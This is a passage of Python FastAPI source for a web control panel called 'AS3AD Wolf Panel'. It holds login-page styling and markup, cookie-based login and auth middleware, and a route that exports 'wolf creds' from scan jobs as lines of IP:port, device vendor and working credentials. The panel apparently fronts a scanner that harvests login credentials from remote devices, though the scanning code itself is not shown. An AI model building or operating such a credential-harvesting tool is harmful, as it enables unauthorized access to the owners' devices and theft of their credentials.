.login-logo h1{font-family:'JetBrains Mono',monospace;font-size:28px;font-weight:700;background:linear-gradient(135deg,#00ff9d,#22d3ee);-webkit-background-clip:text;-webkit-text-fill-color:transparent;letter-spacing:2px;margin-bottom:4px}
.login-logo p{color:#5a5a6a;font-size:12px;letter-spacing:3px;text-transform:uppercase;font-family:'JetBrains Mono',monospace}
.login-field{margin-bottom:20px}
.login-field label{display:block;color:#5a5a6a;font-size:12px;font-weight:600;margin-bottom:8px;text-transform:uppercase;letter-spacing:1px}
.login-field input{width:100%;padding:14px 16px;background:rgba(0,0,0,.4);border:1px solid rgba(255,255,255,.08);border-radius:10px;color:#fff;font-size:15px;font-family:'JetBrains Mono',monospace;transition:all .2s;outline:none}
.login-field input:focus{border-color:#00ff9d;box-shadow:0 0 0 3px rgba(0,255,157,.1);background:rgba(0,255,157,.02)}
.login-field input::placeholder{color:#5a5a6a;opacity:.6}
.login-btn{width:100%;padding:14px;background:linear-gradient(135deg,#00ff9d,#00cc7d);color:#000;border:none;border-radius:10px;font-family:'JetBrains Mono',monospace;font-size:14px;font-weight:700;letter-spacing:2px;cursor:pointer;margin-top:8px;transition:all .2s;box-shadow:0 0 30px rgba(0,255,157,.3)}
.login-btn:hover{transform:translateY(-2px);box-shadow:0 0 40px rgba(0,255,157,.5)}
.login-error{background:rgba(255,56,96,.15);border:1px solid rgba(255,56,96,.4);color:#ff6b8a;padding:10px 14px;border-radius:8px;font-size:13px;margin-bottom:16px;text-align:center}
.login-footer{text-align:center;margin-top:24px;color:#5a5a6a;font-size:11px;font-family:'JetBrains Mono',monospace;letter-spacing:1px}
</style>
</head>
<body>
<div class="login-wrap">
<div class="login-card">
<div class="login-logo">
<span class="login-logo-icon">🐺</span>
<h1>AS3AD</h1>
<p>Wolf Panel</p>
</div>
{ERROR_BLOCK}
<form method="POST" action="/login">
<div class="login-field">
<label>Username</label>
<input type="text" name="username" placeholder="Enter username" required autofocus autocomplete="off">
</div>
<div class="login-field">
<label>Password</label>
<input type="password" name="password" placeholder="Enter password" required autocomplete="off">
</div>
<button type="submit" class="login-btn">LOGIN</button>
</form>
<div class="login-footer">SECURED · As3ad Systems</div>
</div>
</div>
</body>
</html>"""

@app.get("/login", response_class=HTMLResponse)
async def login_page(error: str = ""):
    err = '<div class="login-error">Invalid credentials</div>' if error else ''
    return LOGIN_PAGE.replace("{ERROR_BLOCK}", err)

@app.post("/login")
async def login_post(username: str = Form(...), password: str = Form(...)):
    if username == AUTH_USER and password == AUTH_PASS:
        resp = RedirectResponse(url="/", status_code=303)
        resp.set_cookie(AUTH_COOKIE, AUTH_TOKEN, httponly=True, samesite="lax", max_age=60*60*24*7, path="/")
        return resp
    return RedirectResponse(url="/login?error=1", status_code=303)

@app.get("/logout")
async def logout():
    resp = RedirectResponse(url="/login", status_code=303)
    resp.delete_cookie(AUTH_COOKIE, path="/")
    return resp

@app.middleware("http")
async def as3ad_auth_middleware(request, call_next):
    path = request.url.path
    if path in ("/login", "/health", "/logout"):
        return await call_next(request)
    cookie = request.cookies.get(AUTH_COOKIE)
    if cookie != AUTH_TOKEN:
        p = path.lstrip("/")
        if any(p.startswith(k) for k in API_PATH_PREFIXES):
            return JSONResponse({"detail": "Unauthorized"}, status_code=401)
        return RedirectResponse("/login", status_code=303)
    return await call_next(request)


@app.get("/download-wolf-creds/{jid}")
async def download_wolf_creds(jid: str):
    if jid not in WOLF_SCAN_JOBS: raise HTTPException(404)
    job = WOLF_SCAN_JOBS[jid]
    lines = []
    for r in job.get("results", []):
        creds = r.get("creds") or {}
        if creds.get("success"):
            lines.append("%s:%s | %s | %s" % (r.get("ip",""), r.get("port",""), r.get("vendor",""), creds["success"]))
    if not lines: raise HTTPException(400, "No creds found")
    content = "\n".join(lines) + "\n"
    return StreamingResponse(iter([content]), media_type="text/plain; charset=utf-8",
        headers={"Content-Disposition": f'attachment; filename="wolf_creds_{jid}.txt"'})

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT", "8000")))
